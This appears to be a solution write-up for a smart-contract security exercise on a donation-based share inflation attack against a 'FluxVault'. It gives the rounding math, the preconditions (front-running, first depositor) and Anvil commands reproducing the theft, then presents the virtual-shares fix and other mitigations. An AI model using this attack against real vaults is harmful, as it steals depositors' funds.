# FV-02: Donation-based share inflation (solution)

## Files
- `src/DonationAttacker.sol`: the attacker contract (PoC)
- `test/FluxVaultDonation.t.sol`: exploit tests against the vulnerable `FluxVault`
- `src/FluxVaultFV02Patched.sol`: the fix (virtual shares), changing nothing else
- `test/FluxVaultFV02Patched.t.sol`: proves the fix stops the attack and normal use still works

Place them in a project that has `src/FluxVault.sol`, `forge-std`, and `exploit/FluxAttacker.sol` (for `HonestBorrower`):

```bash
forge test --match-contract FluxVaultDonationTest -vv
forge test --match-contract FluxVaultFV02PatchedTest -vv
```

## The attack
`deposit()` prices shares as `deposit * totalSupply / assetsBefore`, where `assetsBefore` is the raw ETH balance. `receive()` accepts ETH from anyone, so a **donation** raises the balance without minting shares. Integer division rounds **down**.

1. Attacker deposits **1 wei** into an empty vault: 1 share.
2. Attacker sends **10 ETH** straight to the vault: 1 share is now backed by 10 ETH + 1 wei.
3. Victim deposits **15 ETH**: shares = 15e18 * 1 / (10e18 + 1) = 1.4999..., rounded down to **1 share**.
4. The pool holds 25 ETH across 2 shares. Attacker redeems 1 share for 12.5 ETH.

Attacker paid 10 ETH and gets 12.5 ETH. Victim paid 15 ETH and can only redeem 12.5 ETH.

Exact condition: the victim gets 1 share when `donation + 1 <= deposit < 2 * (donation + 1)`. Profit = loss = `(deposit - donation - 1) / 2`, largest (about 25% of the deposit) when the donation is just over half the deposit.

## Preconditions (important)
- The attacker must be (almost) the **only shareholder**: a fresh vault, or one where everyone else has withdrawn. In a vault that already has depositors the donation is mostly shared with them and rounding is negligible. `test_FV02_Precondition_PopulatedVaultIsNotExploitable` shows the attacker losing money.
- The donation must land **before** the victim's deposit. In practice that means front-running the victim in the mempool, or being the first depositor.
- If the donation is larger than the victim's deposit, the victim's shares round to 0 and `deposit()` reverts with "Zero shares". That blocks deposits instead of stealing (`test_FV02_TooLargeDonation_BlocksSmallDepositsInstead`).

## Verified results
Forge tests (all passing): victim withdraws 12.500000000000000001 ETH after depositing 15; attacker profit 2.499999999999999999 ETH.

On Anvil with Cast (real transactions, including gas): attacker net **+2.49989 ETH**, victim net **-2.50007 ETH**.

## Reproducing on Anvil
Use three Anvil accounts: (0) deployer, (1) attacker, (2) victim. Copy the private keys from Anvil's output.

```bash
export RPC_URL=http://127.0.0.1:8545
export K0=<account 0 key>  K1=<account 1 key>  K2=<account 2 key>

# 1. deploy an EMPTY vault, then the attacker (constructor-args must come LAST)
forge create src/FluxVault.sol:FluxVault --rpc-url $RPC_URL --private-key $K0 --broadcast
export VAULT=<Deployed to>
forge create src/DonationAttacker.sol:DonationAttacker --rpc-url $RPC_URL --private-key $K1 \
  --broadcast --constructor-args $VAULT
export ATK=<Deployed to>

# 2. attacker: 1 wei share + 10 ETH donation (value = 10 ETH + 1 wei)
cast send $ATK "prepare()" --value 10000000000000000001 --rpc-url $RPC_URL --private-key $K1
cast balance $VAULT --rpc-url $RPC_URL                          # 10000000000000000001
cast call $VAULT "totalSupply()(uint256)" --rpc-url $RPC_URL    # 1

# 3. victim deposits 15 ETH and receives a single share
cast send $VAULT "deposit()" --value 15ether --rpc-url $RPC_URL --private-key $K2
cast call $VAULT "balanceOf(address)(uint256)" $(cast wallet address --private-key $K2) --rpc-url $RPC_URL   # 1

# 4. attacker cashes out, then the victim withdraws
cast send $ATK "cashOut()" --rpc-url $RPC_URL --private-key $K1
cast send $VAULT "withdraw(uint256)" 1 --rpc-url $RPC_URL --private-key $K2
cast balance $VAULT --rpc-url $RPC_URL                          # ~0
```

## The fix: virtual shares
```
shares = deposit * (totalSupply + 1000) / (assetsBefore + 1)
assets = shares  * (totalAssets + 1)    / (totalSupply + 1000)
```
The 1,000 virtual shares make the share base large from the start, so a donation is spread over it and the rounding error stops mattering. With the fix the attacker loses most of the donation, and the victim loses under 0.01 ETH (compared with 2.5 ETH without it). Fuzzed over donation sizes, the attack is never profitable.

Other mitigations used in practice (none is complete alone):
- A minimum first deposit plus **dead shares** minted to a burn address.
- Tracking assets in an internal variable instead of reading `address(this).balance`.
- `minShares` / `minAssets` slippage parameters, so a depositor can refuse a bad price.

## Caveat
Fixing FV-02 does not fix FV-01 (flash-loan share inflation) or the read-only price distortion, and the FV-01 patch does not fix this. Each patch is independent.